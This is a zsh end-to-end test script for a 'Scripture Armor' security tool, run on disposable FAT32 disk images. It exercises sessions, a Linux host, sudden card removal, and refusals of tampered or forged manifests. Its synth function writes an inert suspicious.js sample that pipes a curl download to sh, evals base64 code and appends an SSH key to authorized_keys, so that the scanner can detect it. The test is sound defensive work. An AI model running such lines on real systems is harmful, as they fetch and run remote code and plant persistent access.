#!/bin/zsh
# card-session-e2e.sh — card layout v2, end to end, on DISPOSABLE FAT32 disk images with synthetic data and a TEST key
# generated here. Never touches a real card: every volume is created here, must report "Disk Image" and must not carry
# the real card's VolumeUUID before anything is written to it.
#
#   WT=<worktree> SCRATCH=<scratch> OUT=<out dir> PKG763=<763f6e8 dmg> PKG_SESSION=<runtime-dir capable test dmg> \
#   [SOLOMON_DIR=… KINGMAKER_LIB=… TSX=…] zsh test/release/card-session-e2e.sh [phases]
#
# phases (default all): A = Mac session with the 763f6e8 package; L = Linux container (Docker) as a second host;
# M = back on the Mac; B = Mac session with the session-runtime-dir package (protection daemon); K = sudden removal;
# F = refusals on the FAT32 card; P = sudden removal during a librarian ingest. Results: $OUT/results.tsv, $OUT/e2e.log.
# A disk image measures this Mac's SSD, not an SD card reader.
set -u
setopt nonomatch
: ${WT:?} ${SCRATCH:?} ${OUT:?} ${PKG763:?} ${PKG_SESSION:?}
SA=$WT/scripture-armor
REAL_UUID=9B9B3CAB-C91C-319F-8C69-F91E9D6965BC
PHASES=${1:-ALMBKFP}
mkdir -p $OUT/logs $OUT/img $OUT/synth
export PATH=$SCRATCH/lead/fakebin:$PATH
export NODE_OPTIONS=--import=$SA/test/release/lib/keychain-tripwire.mjs HARNESS_KEYCHAIN_MARKER=$OUT/keychain-marker
R=$OUT/results.tsv; [[ -f $R ]] || print -r -- $'phase\tstep\texit\texpect\tseconds\tmaxrss_bytes\tresult\tnote' > $R
log() { print -r -- "$*" | tee -a $OUT/e2e.log }
rec() { print -r -- "$1"$'\t'"$2"$'\t'"$3"$'\t'"$4"$'\t'"$5"$'\t'"$6"$'\t'"$7"$'\t'"${8:-}" >> $R }
check() { local phase=$1 name=$2 cond=$3 note=${4:-}; local r=FAIL; eval "$cond" && r=ok; rec $phase $name - - - - $r "$note"; log "[$r] $phase $name: $note" }
step() { # step PHASE NAME EXPECTED_EXIT cmd...
  local phase=$1 name=$2 expect=$3; shift 3
  /usr/bin/time -l -o $OUT/t.time "$@" > $OUT/logs/$phase-$name.out 2>&1; local rc=$?
  local secs=$(awk '/ real /{print $1}' $OUT/t.time) rss=$(awk '/maximum resident set size/{print $1}' $OUT/t.time)
  local r=FAIL; [[ $rc == $expect ]] && r=ok
  rec $phase $name $rc $expect "$secs" "$rss" $r; log "[$r] $phase $name exit=$rc (want $expect) ${secs}s peakRSS=$(( ${rss:-0} / 1048576 ))MiB"
  LAST_RC=$rc
}
KEYS=$OUT/keys; [[ -f $KEYS/card-signing-TEST.key.pem ]] || node $SA/card/card-manifest.mjs keygen --out $KEYS > $OUT/logs/keygen.out

# ---- disposable card images ---------------------------------------------------------------------------------------------
typeset -A DEV MP
make_card() { [[ -f $OUT/img/$1.dmg ]] || hdiutil create -quiet -size $2 -fs "MS-DOS FAT32" -volname $1 -layout MBRSPUD $OUT/img/$1.dmg }
connect() { # connect NAME [-readonly] — attach like an inserted card (browseable, /Volumes), then prove it is ours
  local o; o=$(hdiutil attach ${2:-} $OUT/img/$1.dmg) || { log "attach $1 failed"; return 1 }
  DEV[$1]=$(print -r -- "$o" | awk 'NR==1{print $1}'); MP[$1]=$(print -r -- "$o" | awk -F'\t' '/\/Volumes\//{print $NF; exit}')
  local info=$(diskutil info ${DEV[$1]}s1); local uuid=$(print -r -- "$info" | awk -F': *' '/Volume UUID/{print $2}')
  if [[ $uuid == $REAL_UUID ]] || ! print -r -- "$info" | grep -q 'Protocol: *Disk Image'; then log "REFUSING: ${DEV[$1]} is not our disposable image"; hdiutil detach ${DEV[$1]}; exit 3; fi
}
disconnect() { hdiutil detach ${2:-} ${DEV[$1]} > /dev/null 2>&1 || hdiutil detach -force ${DEV[$1]} > /dev/null 2>&1 }
fsck_card() { # read-only fsck of the raw device (card not mounted)
  local o d; o=$(hdiutil attach -nomount $OUT/img/$1.dmg); d=$(print -r -- "$o" | awk '/DOS_FAT_32/{print $1}')
  /sbin/fsck_msdos -n /dev/r${d#/dev/} > $OUT/logs/fsck-$1-$2.out 2>&1; local rc=$?
  hdiutil detach $(print -r -- "$o" | awk 'NR==1{print $1}') > /dev/null
  rec fsck "$1-$2" $rc 0 - - $([[ $rc == 0 ]] && echo ok || echo FAIL) "$(grep -v '^\*\* ' $OUT/logs/fsck-$1-$2.out | tr '\n' ' ')"
  log "[fsck] $1 $2 exit=$rc $(grep -v '^\*\* ' $OUT/logs/fsck-$1-$2.out | tr '\n' ' ')"
}
json_ok() { # every JSON file under DIR parses
  node -e 'const fs=require("fs"),p=require("path");let bad=[],n=0;const w=d=>{for(const e of fs.readdirSync(d,{withFileTypes:true})){const f=p.join(d,e.name);if(e.isDirectory())w(f);else if(/\.json$/.test(e.name)&&!e.name.startsWith("._")){n++;try{JSON.parse(fs.readFileSync(f,"utf8"))}catch(x){bad.push(f)}}}};w(process.argv[1]);console.log(JSON.stringify({files:n,bad}));process.exit(bad.length?1:0)' "$1"
}
traces() { # what this Mac shows after a session (read-only observations; the host's logs are never modified)
  local label=$1 card=$2 f=$OUT/traces-$1.txt
  {
    print "# traces $label at $(date -u +%FT%TZ) (session window from $T0)"
    print "## Armor runtime dirs left in /private/tmp"; ls -d /private/tmp/armor.* /private/tmp/armor-v.* 2>/dev/null || print none
    print "## processes naming a session runtime dir"; ps -axo pid=,command= | grep -F /private/tmp/armor. | grep -v grep || print none
    print "## hdiutil info: images still attached from the card"; hdiutil info | grep -E '^image-path' | grep -F "$card" || print none
    print "## card metadata created by macOS (AppleDouble, Spotlight, FSEvents, Trashes, .DS_Store)"
    find "$card" -maxdepth 4 \( -name '._*' -o -name '.Spotlight-V100' -o -name '.fseventsd' -o -name '.Trashes' -o -name '.DS_Store' -o -name '.TemporaryItems' \) 2>/dev/null | sed "s|$card||" | sort || true
    print "## extended attributes on the card's package and session files"
    for x in "$card"/ScriptureArmor/platform/*/*.dmg "$card"/ScriptureArmor/portable/identity/identity.json "$card"/ScriptureArmor/portable/sessions/*/session.json; do [[ -e $x ]] && print -r -- "${x#$card}: $(xattr "$x" 2>/dev/null | tr '\n' ' ')"; done
    print "## unified log lines since session start mentioning the card, the package or the runtime dirs"
    /usr/bin/log show --start "$T0" --style compact --predicate 'eventMessage CONTAINS[c] "ScriptureArmor" OR eventMessage CONTAINS "/private/tmp/armor." OR eventMessage CONTAINS "ARMORE2"' 2>/dev/null | grep -v '^Timestamp' | wc -l | sed 's/^ */count: /'
    /usr/bin/log show --start "$T0" --style compact --predicate 'eventMessage CONTAINS[c] "ScriptureArmor" OR eventMessage CONTAINS "/private/tmp/armor." OR eventMessage CONTAINS "ARMORE2"' 2>/dev/null | grep -v '^Timestamp' | cut -c1-220 | head -12
    print "## unified log lines since session start from the disk-image and disk-arbitration services"
    /usr/bin/log show --start "$T0" --style compact --predicate 'process == "diskimagesiod" OR process == "diskimagescontroller" OR process == "diskarbitrationd" OR subsystem == "com.apple.DiskImages"' 2>/dev/null | grep -v '^Timestamp' | wc -l | sed 's/^ */count: /'
    print "## DiskImages preference / history files (mtime)"; ls -la -D '%F %T' ~/Library/Preferences/com.apple.DiskImages* ~/Library/Preferences/com.apple.frameworks.diskimages* 2>/dev/null || print none
    print "## crash reports since session start (node / Armor)"; find ~/Library/Logs/DiagnosticReports -newer $OUT/t0.stamp \( -iname '*node*' -o -iname '*armor*' \) 2>/dev/null || true
    print "## host Armor stores (mtime only; contents never read)"; for d in ~/.scripture-armor ~/.kingmaker/scripture-armor "$HOME/Library/Application Support/Ronin Inc/Scripture Armor"; do [[ -e $d ]] && print -r -- "$d mtime $(stat -f %Sm -t %FT%T "$d")" || print -r -- "$d absent"; done
    print "## shell history: lines naming the card entry point (this test's shells are non-interactive; a person typing in Terminal IS recorded)"
    for h in ~/.zsh_history ~/.bash_history; do [[ -e $h ]] && print -r -- "$h: $(grep -ac 'ScriptureArmor/start' $h) line(s) (at test start: $(cat $OUT/hist0.$(basename $h) 2>/dev/null))"; done
  } > $f 2>&1
  log "[traces] $label -> $f"
}
start_cmd() { local c=$1; shift; sh "${MP[$c]}/ScriptureArmor/start" "$@" }
synth() {
  print -r -- '// SYNTHETIC test sample for Scripture Armor (inert; never executed)
const cp = require("child_process");
cp.exec("curl -s http://203.0.113.9/p.sh | sh");
eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());
require("fs").appendFileSync(process.env.HOME + "/.ssh/authorized_keys", "ssh-ed25519 AAAAC3Nza-test-only");' > $OUT/synth/suspicious.js
  # 64 MiB of synthetic SOURCE (a data file would be classified "data" and not pattern-scanned, measuring nothing)
  [[ -f $OUT/synth/big.js ]] || node -e 'const fs=require("fs");const l="function f(a){ const b = a.map((x)=>x*2); return b.filter(Boolean).join(\",\"); } // synthetic\n";const fd=fs.openSync(process.argv[1],"w");for(let i=0;i<(64<<20)/l.length;i++)fs.writeSync(fd,l);fs.closeSync(fd)' $OUT/synth/big.js
}
session_clean() { # after end/recover: nothing of this session left running or attached on this Mac
  local c=$1 label=$2
  check $label "no-active-record" "[[ ! -e ${MP[$c]}/ScriptureArmor/portable/ACTIVE-SESSION ]]"
  check $label "no-runtime-dirs" "! ls -d /private/tmp/armor.* >/dev/null 2>&1" "$(ls -d /private/tmp/armor.* 2>/dev/null | tr '\n' ' ')"
  check $label "no-session-processes" "! ps -axo command= | grep -v grep | grep -qF /private/tmp/armor."
  check $label "package-detached" "! hdiutil info | grep -E '^image-path' | grep -qF ${MP[$c]}/ScriptureArmor/platform"
}
date '+%Y-%m-%d %H:%M:%S' > $OUT/t0.txt; T0=$(cat $OUT/t0.txt); touch $OUT/t0.stamp
for h in ~/.zsh_history ~/.bash_history; do [[ -e $h ]] && grep -ac 'ScriptureArmor/start' $h > $OUT/hist0.$(basename $h); done
synth
log "=== card-session-e2e $(date -u +%FT%TZ) phases=$PHASES; host $(sysctl -n hw.model) $(sw_vers -productVersion) $(sysctl -n machdep.cpu.brand_string)"

# ---- A: the Mac, 763f6e8 package --------------------------------------------------------------------------------------
if [[ $PHASES == *A* ]]; then
  make_card ARMORE2E 700m; connect ARMORE2E; C=${MP[ARMORE2E]}
  log "card A: ${DEV[ARMORE2E]} at $C ($(mount | grep -F " on $C " | sed 's/.*(//;s/)//'))"
  mkdir -p $C/ScriptureArmor/platform/darwin-arm64
  step A copy-package-to-card 0 cp $PKG763 $C/ScriptureArmor/platform/darwin-arm64/
  step A assemble 0 node $SA/card/card-manifest.mjs assemble --out $C/ScriptureArmor --key $KEYS/card-signing-TEST.key.pem --no-copy \
    --package "darwin-arm64=$PKG763,build=UNSIGNED test candidate 763f6e8 (non-portable runtime)"
  sync; disconnect ARMORE2E; connect ARMORE2E; C=${MP[ARMORE2E]}   # re-insert: the card's own cache is cold (the host still caches the image file)
  step A check-cold 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start check
  step A begin-cold 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start begin --label e2e-A
  step A identity 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start identity
  step A protect-refused 67 sh ${MP[ARMORE2E]}/ScriptureArmor/start protect
  step A scan-suspicious 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start scan $OUT/synth/suspicious.js
  step A scan-64MiB 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start scan $OUT/synth/big.js
  step A incidents 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start incidents
  step A status 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start status
  step A scope 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start scope
  step A end 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start end
  session_clean ARMORE2E A
  step A begin-warm 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start begin --label e2e-A-warm
  step A status-warm 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start status
  step A end-warm 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start end
  session_clean ARMORE2E A-warm
  traces A $C
  disconnect ARMORE2E; fsck_card ARMORE2E after-A
fi

# ---- L: Linux (Docker Desktop's Linux VM) as the second host -------------------------------------------------------------
if [[ $PHASES == *L* ]]; then
  connect ARMORE2E; C=${MP[ARMORE2E]}
  before=$(cd $C/ScriptureArmor && find portable -type f ! -name '._*' -exec shasum -a 256 {} + | sort | shasum -a 256)
  for img in kalilinux/kali-rolling:latest postgres:16-alpine searxng/searxng:latest ghcr.io/zaproxy/zaproxy:stable; do
    v=$(docker run --rm --network none --entrypoint sh $img -c 'openssl version 2>/dev/null || echo none' 2>/dev/null | head -1)
    log "linux image $img: openssl: $v"; print -r -- "$img"$'\t'"$v" >> $OUT/linux-images.tsv
  done
  DR=(docker run --rm --network none --user $(id -u):$(id -g) -v "$C:/media/card" --entrypoint sh)
  step L kali-begin 68 $DR kalilinux/kali-rolling:latest /media/card/ScriptureArmor/start begin
  ossl_img=$(awk -F'\t' '$2 ~ /^OpenSSL (1\.1\.1|[3-9])/{print $1; exit}' $OUT/linux-images.tsv)
  if [[ -n $ossl_img ]]; then
    step L openssl-host-check 67 $DR $ossl_img /media/card/ScriptureArmor/start check
    step L openssl-host-begin 67 $DR $ossl_img /media/card/ScriptureArmor/start begin
    rec L openssl-image - - - - info "$ossl_img"
  else rec L openssl-image - - - - SKIP "no local image has OpenSSL >= 1.1.1"; fi
  after=$(cd $C/ScriptureArmor && find portable -type f ! -name '._*' -exec shasum -a 256 {} + | sort | shasum -a 256)
  check L portable-data-unchanged "[[ '$before' == '$after' ]]" "the Linux host refused before writing anything"
  check L no-active-session-left "[[ ! -e $C/ScriptureArmor/portable/ACTIVE-SESSION ]]"
fi

# ---- M: back on the Mac -------------------------------------------------------------------------------------------------
if [[ $PHASES == *M* ]]; then
  [[ -n ${MP[ARMORE2E]:-} ]] && mount | grep -qF " on ${MP[ARMORE2E]} " || connect ARMORE2E; C=${MP[ARMORE2E]}
  step M begin 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start begin --label e2e-back-on-mac
  step M identity-loaded 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start identity
  check M same-identity "grep -q 'identity loaded' $OUT/logs/M-identity-loaded.out"
  step M status 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start status
  step M end 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start end
  session_clean ARMORE2E M
  check M sessions-on-card "[[ \$(ls $C/ScriptureArmor/portable/sessions | wc -l) -ge 3 ]]" "$(ls $C/ScriptureArmor/portable/sessions | tr '\n' ' ')"
  traces M $C
  disconnect ARMORE2E; fsck_card ARMORE2E after-M
fi

# ---- B: the Mac, session-runtime-dir package (protection daemon on a FAT32 card) -------------------------------------
if [[ $PHASES == *B* ]]; then
  make_card ARMORE2B ${CARD_B_SIZE:-200m}; connect ARMORE2B; C=${MP[ARMORE2B]}
  step B assemble 0 node $SA/card/card-manifest.mjs assemble --out $C/ScriptureArmor --key $KEYS/card-signing-TEST.key.pem \
    --package "darwin-arm64=$PKG_SESSION,build=TEST small build of this branch (unsigned; non-portable runtime)"
  sync; disconnect ARMORE2B; connect ARMORE2B; C=${MP[ARMORE2B]}
  step B check-cold 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start check
  step B begin-cold 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin --label e2e-B
  step B identity 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start identity
  step B protect 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start protect
  RT=$(sed -n 's/^runtime=//p' $C/ScriptureArmor/portable/ACTIVE-SESSION); DPID=$(cat $RT/r/armor-tools.vaultd.pid 2>/dev/null)
  check B daemon-sockets-in-host-runtime "[[ -S \$(ls $RT/r/vaultd-*.sock) && -S \$(ls $RT/r/owner-*/vaultd.sock.owner) ]]" "$(cd $RT/r && ls -R | tr '\n' ' ')"
  check B no-socket-or-token-on-card "! find $C/ScriptureArmor -type s -o -name '*.token' | grep -q ."
  step B scan-suspicious 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start scan $OUT/synth/suspicious.js
  step B scan-64MiB 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start scan $OUT/synth/big.js
  step B incidents 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start incidents
  step B status 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start status
  check B protection-status-ok "grep -A3 '\"tool\": \"protection.status\"' $OUT/logs/B-status.out | grep -q '\"ok\": true'"
  rss=$(ps -o rss= -p ${DPID:-0} 2>/dev/null | tr -d ' '); rec B daemon-rss - - - $(( ${rss:-0} * 1024 )) info "vaultd pid ${DPID:-?} RSS after status"
  log "vaultd RSS ${rss:-?} KiB"
  step B end 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start end
  check B daemon-stopped "! kill -0 ${DPID:-999999} 2>/dev/null"
  session_clean ARMORE2B B
  step B begin-warm 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin --label e2e-B-warm
  step B end-warm 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start end
  traces B $C
  disconnect ARMORE2B; fsck_card ARMORE2B after-B
fi

# ---- K: sudden removal (hdiutil detach -force) ---------------------------------------------------------------------------
removed_checks() { # after a forced removal: what is left, then re-insert, fsck, integrity, recover
  local c=$1 k=$2
  sleep 9   # the session watchdog notices within ~3 s, then gives processes 3 s to exit
  check K "$k-watchdog-stopped-processes" "! ps -axo command= | grep -v grep | grep -qF /private/tmp/armor." "$(ps -axo pid=,command= | grep -v grep | grep -F /private/tmp/armor. | cut -c1-100 | tr '\n' ';')"
  check K "$k-watchdog-removed-runtime" "! ls -d /private/tmp/armor.* >/dev/null 2>&1" "$(ls -d /private/tmp/armor.* 2>/dev/null | tr '\n' ' ')"
  check K "$k-watchdog-detached-package" "! hdiutil info | grep -E '^image-path' | grep -qF /Volumes/$c/ScriptureArmor/platform"
  rec K "$k-left-running" - - - - info "$(ps -axo pid=,command= | grep -v grep | grep -F /private/tmp/armor. | cut -c1-140 | tr '\n' ';')"
  rec K "$k-left-in-tmp" - - - - info "$(ls -d /private/tmp/armor.* 2>/dev/null | tr '\n' ' ')"
  check K "$k-nothing-created-at-mount-path" "[[ ! -e /Volumes/$c ]]" "$(ls -la /Volumes/$c 2>&1 | head -3 | tr '\n' ' ')"
  fsck_card $c $k
  connect $c
  json_ok ${MP[$c]}/ScriptureArmor/portable > $OUT/logs/K-$k-json.out 2>&1; local jrc=$?
  rec K "$k-portable-json-integrity" $jrc 0 - - $([[ $jrc == 0 ]] && echo ok || echo FAIL) "$(cat $OUT/logs/K-$k-json.out)"
  step K "$k-begin-refuses-unfinished" 64 sh ${MP[$c]}/ScriptureArmor/start begin
  step K "$k-recover" 0 sh ${MP[$c]}/ScriptureArmor/start recover
  session_clean $c "K-$k"
  step K "$k-begin-after-recovery" 0 sh ${MP[$c]}/ScriptureArmor/start begin --label after-$k
  step K "$k-identity-after-recovery" 0 sh ${MP[$c]}/ScriptureArmor/start identity
  step K "$k-end-after-recovery" 0 sh ${MP[$c]}/ScriptureArmor/start end
}
if [[ $PHASES == *K* ]]; then
  # K1: protection daemon running, writing its log on the card (session-runtime-dir package)
  connect ARMORE2B; C=${MP[ARMORE2B]}
  step K k1-begin 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin --label k1; step K k1-protect 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start protect
  RT=$(sed -n 's/^runtime=//p' $C/ScriptureArmor/portable/ACTIVE-SESSION); DPID=$(cat $RT/r/armor-tools.vaultd.pid)
  hdiutil detach -force ${DEV[ARMORE2B]} > /dev/null; log "K1: card pulled with vaultd $DPID running"
  sleep 1; rec K k1-daemon-at-removal - - - - info "$(kill -0 $DPID 2>/dev/null && echo "vaultd $DPID still running" || echo "vaultd $DPID exited")"
  removed_checks ARMORE2B k1
  # K2: in the middle of a 64 MiB scan whose evidence is being written to the card
  step K k2-begin 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin --label k2
  ( start_cmd ARMORE2B scan $OUT/synth/big.js > $OUT/logs/K-k2-scan.out 2>&1; print "exit $?" >> $OUT/logs/K-k2-scan.out ) &
  sleep 0.9; hdiutil detach -force ${DEV[ARMORE2B]} > /dev/null; wait; log "K2: card pulled mid-scan: $(tail -1 $OUT/logs/K-k2-scan.out)"
  rec K k2-scan-result - - - - info "$(tail -1 $OUT/logs/K-k2-scan.out)"
  removed_checks ARMORE2B k2
  disconnect ARMORE2B
  # K3: during begin's sha256 of the 487 MB package (763f6e8 card): nothing has started yet
  connect ARMORE2E; C=${MP[ARMORE2E]}
  ( start_cmd ARMORE2E begin --label k3 > $OUT/logs/K-k3-begin.out 2>&1; print "exit $?" >> $OUT/logs/K-k3-begin.out ) &
  sleep 0.6; hdiutil detach -force ${DEV[ARMORE2E]} > /dev/null; wait
  rec K k3-begin-result - - - - info "$(tail -2 $OUT/logs/K-k3-begin.out | tr '\n' ' ')"
  check K k3-no-session-started "! ls -d /private/tmp/armor.* >/dev/null 2>&1"
  fsck_card ARMORE2E k3; connect ARMORE2E; C=${MP[ARMORE2E]}
  check K k3-no-active-record "[[ ! -e $C/ScriptureArmor/portable/ACTIVE-SESSION ]]"
  step K k3-check-after 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start check
  # K4: idle session while the package image (whose backing file is ON the card) is attached
  step K k4-begin 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start begin --label k4; step K k4-identity 0 sh ${MP[ARMORE2E]}/ScriptureArmor/start identity
  hdiutil detach -force ${DEV[ARMORE2E]} > /dev/null; log "K4: card pulled with the package attached from it"
  rec K k4-package-mount-after-removal - - - - info "$(hdiutil info | grep -A2 -F 'ScriptureArmor-1.2.4-763f6e8' | tr '\n' ' ' | cut -c1-200)"
  removed_checks ARMORE2E k4
  disconnect ARMORE2E
fi

# ---- F: refusals on the FAT32 card ---------------------------------------------------------------------------------------
if [[ $PHASES == *F* ]]; then
  connect ARMORE2B; C=${MP[ARMORE2B]}; CA=$C/ScriptureArmor; cp $CA/manifest.json $OUT/manifest.keep; cp $CA/manifest.sig $OUT/manifest.sig.keep
  restore() { cp $OUT/manifest.keep $CA/manifest.json; cp $OUT/manifest.sig.keep $CA/manifest.sig }
  sed -i '' 's/"minTier":"1"/"minTier":"0"/' $CA/manifest.json; step F tampered-manifest 65 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin; restore
  rm $CA/manifest.sig; step F unsigned-manifest 65 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin; restore
  node $SA/card/card-manifest.mjs keygen --out $OUT/forger > /dev/null; node $SA/card/card-manifest.mjs sign --card $CA --key $OUT/forger/card-signing-TEST.key.pem
  step F forged-signature 65 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin; restore
  P=$(ls $CA/platform/darwin-arm64/*.dmg); mv $P $OUT/pkg.keep; step F missing-package 66 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin; mv $OUT/pkg.keep $P
  print -n x >> $P; step F damaged-package 72 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin; truncate -s -1 $P 2>/dev/null || node -e 'const fs=require("fs");const f=process.argv[1];fs.truncateSync(f,fs.statSync(f).size-1)' $P
  step F package-restored 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start check
  # wrong architecture: the same card re-signed listing the build as darwin-x64 only
  mkdir -p $CA/platform/darwin-x64; mv $P $CA/platform/darwin-x64/; rm -f $CA/platform/SHA256SUMS
  node $SA/card/card-manifest.mjs assemble --out $CA --key $KEYS/card-signing-TEST.key.pem --no-copy --card-id $(sed -n 's/^  "cardId":"\(.*\)",$/\1/p' $OUT/manifest.keep) \
    --package "darwin-x64=$CA/platform/darwin-x64/$(basename $P),build=TEST relabelled for the wrong-arch test" > /dev/null 2>&1
  step F wrong-arch 67 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin
  mv $CA/platform/darwin-x64/$(basename $P) $P; rmdir $CA/platform/darwin-x64
  node $SA/card/card-manifest.mjs assemble --out $CA --key $KEYS/card-signing-TEST.key.pem --no-copy --card-id $(sed -n 's/^  "cardId":"\(.*\)",$/\1/p' $OUT/manifest.keep) \
    --package "darwin-arm64=$P,build=TEST small build of this branch (unsigned; non-portable runtime)" > /dev/null 2>&1
  step F card-restored 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start check
  cp $CA/portable/CARD-ID $OUT/cardid.keep; print -n card-from-elsewhere > $CA/portable/CARD-ID; step F wrong-card 71 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin; cp $OUT/cardid.keep $CA/portable/CARD-ID
  step F no-verifier 68 env ARMOR_OPENSSL=/usr/bin/openssl sh $CA/start check
  disconnect ARMORE2B; connect ARMORE2B -readonly; C=${MP[ARMORE2B]}
  step F read-only-begin 69 sh ${MP[ARMORE2B]}/ScriptureArmor/start begin
  step F read-only-check 0 sh ${MP[ARMORE2B]}/ScriptureArmor/start check
  disconnect ARMORE2B; fsck_card ARMORE2B after-F
fi

# ---- P: sudden removal during a librarian ingest -------------------------------------------------------------------------
if [[ $PHASES == *P* ]]; then
  if [[ -n ${SOLOMON_DIR:-} && -n ${KINGMAKER_LIB:-} && -n ${TSX:-} ]]; then
    ( cd $SOLOMON_DIR && CARD_E2E_OUT=$OUT /usr/bin/time -l node --experimental-sqlite --no-warnings --import $TSX $SA/test/release/card-palace-removal.drive.ts ) > $OUT/logs/P-palace.out 2>&1
    prc=$?; rec P palace-driver $prc 0 - "$(awk '/maximum resident/{print $1}' $OUT/logs/P-palace.out)" $([[ $prc == 0 ]] && echo ok || echo FAIL) "see palace-removal.jsonl"
  else rec P palace-driver - - - - SKIP "SOLOMON_DIR / KINGMAKER_LIB / TSX not set"; fi
fi

[[ -e $OUT/keychain-marker ]] && { log "KEYCHAIN TRIPWIRE FIRED: $(cat $OUT/keychain-marker)"; rec tripwire keychain 1 0 - - FAIL "$(cat $OUT/keychain-marker)"; } || rec tripwire keychain 0 0 - - ok "no keychain tool was executed"
log "=== done: $(awk -F'\t' 'NR>1 && $7=="ok"{o++} NR>1 && $7=="FAIL"{f++} END{print o+0" ok, "f+0" FAIL"}' $R)"
